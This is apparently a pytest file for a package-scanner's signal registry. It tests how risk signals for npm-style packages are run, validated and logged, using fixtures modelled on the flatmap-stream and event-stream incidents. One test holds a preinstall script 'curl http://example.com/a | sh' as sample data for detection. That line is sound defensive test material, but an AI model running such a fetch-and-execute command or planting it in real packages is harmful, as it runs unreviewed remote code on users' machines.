# test_signal_registry.py: Phase 2, Step 1. The checkpoint that runs signals.
# The signals below are small examples written only for these tests (real ones arrive in Steps 3 to 5).
# Every test builds its own SignalRegistry, so nothing leaks between tests.
import logging
import math
from dataclasses import replace

import pytest

from app import config
from app.models import PackageMetadata, SignalFlag
from app.signals import SignalRegistry, run_signals
from tests.signal_helpers import day, event_stream_metadata, flatmap_stream_metadata, lodash_metadata

YOUNG_PACKAGE_DAYS = 90  # test-only number; the real threshold lives in config.py from Step 5


def make_registry_with_a_young_package_signal() -> SignalRegistry:
    registry = SignalRegistry()

    @registry.register("young_package", category="health")
    def young_package(metadata: PackageMetadata) -> list[SignalFlag]:
        if metadata.first_published is None or metadata.fetched_at is None:
            return []  # unknown is never a reason to warn
        age_days = (metadata.fetched_at - metadata.first_published).days
        if age_days >= YOUNG_PACKAGE_DAYS:
            return []
        return [SignalFlag("young_package", 0.6, f"{metadata.name} was first published only {age_days} days ago.")]

    return registry


# ---------- running signals ----------

def test_no_signals_means_no_flags() -> None:
    assert SignalRegistry().run(lodash_metadata()) == []


def test_the_shared_registry_runs_and_returns_a_list() -> None:
    assert isinstance(run_signals(lodash_metadata()), list)


def test_a_signal_that_finds_nothing_returns_no_flags() -> None:
    assert make_registry_with_a_young_package_signal().run(lodash_metadata()) == []  # 14 years old


def test_a_signal_raises_a_flag_with_a_plain_reason() -> None:
    nineteen_days_old = replace(flatmap_stream_metadata(), first_published=day(2018, 11, 1))  # "today" is 20 Nov 2018

    [flag] = make_registry_with_a_young_package_signal().run(nineteen_days_old)

    assert (flag.signal_id, flag.points) == ("young_package", 0.6)
    assert flag.reason == "flatmap-stream was first published only 19 days ago."


def test_unknown_values_raise_no_flag() -> None:
    nothing_known = PackageMetadata(name="mystery", version="1.0.0")
    assert make_registry_with_a_young_package_signal().run(nothing_known) == []


def test_every_signal_gets_the_package_and_flags_come_back_in_registration_order() -> None:
    registry = SignalRegistry()

    @registry.register("no_repository", category="health")
    def no_repository(metadata: PackageMetadata) -> list[SignalFlag]:
        return [] if metadata.repository_url else [SignalFlag("no_repository", 0.4, f"{metadata.name} links to no repository.")]

    @registry.register("one_maintainer", category="health")
    def one_maintainer(metadata: PackageMetadata) -> list[SignalFlag]:
        return [SignalFlag("one_maintainer", 0.3, "Only one person can publish it.")] if len(metadata.maintainers or []) == 1 else []

    flags = registry.run(flatmap_stream_metadata())

    assert [flag.signal_id for flag in flags] == ["no_repository", "one_maintainer"]
    assert registry.run(lodash_metadata()) == []
    assert [flag.signal_id for flag in registry.run(event_stream_metadata())] == []  # two maintainers and a repository


def test_one_signal_may_raise_several_flags() -> None:
    registry = SignalRegistry()

    @registry.register("install_script", category="behaviour")
    def install_script(metadata: PackageMetadata) -> list[SignalFlag]:
        return [SignalFlag("install_script", 0.9, f"{name} runs: {command}") for name, command in metadata.install_scripts.items()]

    scripts = {"preinstall": "curl http://example.com/a | sh", "postinstall": "node setup.js"}
    flags = registry.run(PackageMetadata(name="demo", version="1.0.0", install_scripts=scripts))

    assert [flag.reason for flag in flags] == ["preinstall runs: curl http://example.com/a | sh", "postinstall runs: node setup.js"]


# ---------- the runner protects the scan from bad signals ----------

@pytest.mark.parametrize(
    "bad_flag, why",
    [
        (SignalFlag("odd", 1.5, "too high"), "points 1.5 is outside 0 to 1"),
        (SignalFlag("odd", -0.1, "too low"), "points -0.1 is outside 0 to 1"),
        (SignalFlag("odd", math.nan, "not a number"), "nan"),
        (SignalFlag("odd", math.inf, "infinite"), "inf"),
        (SignalFlag("odd", 0.5, ""), "the reason is empty"),
        (SignalFlag("odd", 0.5, "   "), "the reason is empty"),
        (SignalFlag("another_id", 0.5, "wrong id"), "does not match"),
        ("not a flag at all", "not a SignalFlag"),
    ],
)
def test_a_bad_flag_is_dropped_and_logged_but_good_ones_still_come_through(
    bad_flag: object, why: str, caplog: pytest.LogCaptureFixture
) -> None:
    registry = SignalRegistry()
    good_flag = SignalFlag("odd", 0.5, "fine")
    registry.register("odd", category="health")(lambda metadata: [bad_flag, good_flag])

    with caplog.at_level(logging.WARNING):
        flags = registry.run(lodash_metadata())

    assert flags == [good_flag]
    assert "dropped" in caplog.text and why in caplog.text


@pytest.mark.parametrize("points", [0, 0.0, 1, 1.0])
def test_the_edge_values_zero_and_one_are_allowed(points: float) -> None:
    registry = SignalRegistry()
    registry.register("edge", category="health")(lambda metadata: [SignalFlag("edge", points, "on the edge")])

    assert len(registry.run(lodash_metadata())) == 1


def test_a_crashing_signal_is_skipped_and_the_others_still_run(caplog: pytest.LogCaptureFixture) -> None:
    registry = SignalRegistry()

    @registry.register("broken", category="behaviour")
    def broken(metadata: PackageMetadata) -> list[SignalFlag]:
        raise RuntimeError("something unexpected")

    registry.register("steady", category="health")(lambda metadata: [SignalFlag("steady", 0.2, "still works")])

    with caplog.at_level(logging.ERROR):
        flags = registry.run(lodash_metadata())

    assert [flag.signal_id for flag in flags] == ["steady"]
    assert "'broken' crashed on lodash@4.17.21" in caplog.text


def test_a_signal_that_forgets_to_return_a_list_is_skipped(caplog: pytest.LogCaptureFixture) -> None:
    registry = SignalRegistry()
    registry.register("forgetful", category="health")(lambda metadata: None)

    with caplog.at_level(logging.WARNING):
        assert registry.run(lodash_metadata()) == []

    assert "returned NoneType instead of a list" in caplog.text


# ---------- signing up ----------

def test_registering_the_same_id_twice_is_refused() -> None:
    registry = SignalRegistry()
    registry.register("typosquat", category="typosquat")(lambda metadata: [])

    with pytest.raises(ValueError, match="already registered"):
        registry.register("typosquat", category="typosquat")


def test_an_unknown_category_is_refused() -> None:
    with pytest.raises(ValueError, match="Unknown signal category"):
        SignalRegistry().register("odd", category="vibes")


def test_the_registry_remembers_ids_and_categories() -> None:
    registry = SignalRegistry()
    registry.register("typosquat", category="typosquat")(lambda metadata: [])
    registry.register("install_script", category="behaviour")(lambda metadata: [])

    assert registry.signal_ids() == ["typosquat", "install_script"]
    assert registry.category_of("install_script") == "behaviour"
    with pytest.raises(KeyError):
        registry.category_of("nope")


def test_the_decorator_hands_the_function_back_so_it_can_be_called_directly() -> None:
    registry = SignalRegistry()

    @registry.register("direct", category="health")
    def direct(metadata: PackageMetadata) -> list[SignalFlag]:
        return [SignalFlag("direct", 0.1, "called by hand")]

    assert direct(lodash_metadata())[0].reason == "called by hand"


def test_the_config_categories_match_the_three_signal_inputs_of_the_formula() -> None:
    assert config.SIGNAL_CATEGORIES == ("behaviour", "typosquat", "health")
    assert (config.SIGNAL_MIN_POINTS, config.SIGNAL_MAX_POINTS) == (0.0, 1.0)


def test_run_reporting_failures_names_the_signals_that_crashed_or_gave_a_bad_flag() -> None:
    local = SignalRegistry()

    @local.register("fine", category="health")
    def fine(metadata):
        return [SignalFlag("fine", 0.2, "a reason")]

    @local.register("crashes", category="health")
    def crashes(metadata):
        raise RuntimeError("boom")

    @local.register("not_a_list", category="behaviour")
    def not_a_list(metadata):
        return None

    @local.register("bad_points", category="typosquat")
    def bad_points(metadata):
        return [SignalFlag("bad_points", 7.0, "too many points")]

    flags, failed = local.run_reporting_failures(PackageMetadata(name="demo", version="1.0.0"))

    assert [flag.signal_id for flag in flags] == ["fine"]
    assert failed == ["crashes", "not_a_list", "bad_points"]
    assert local.run(PackageMetadata(name="demo", version="1.0.0")) == flags  # run() still gives just the flags
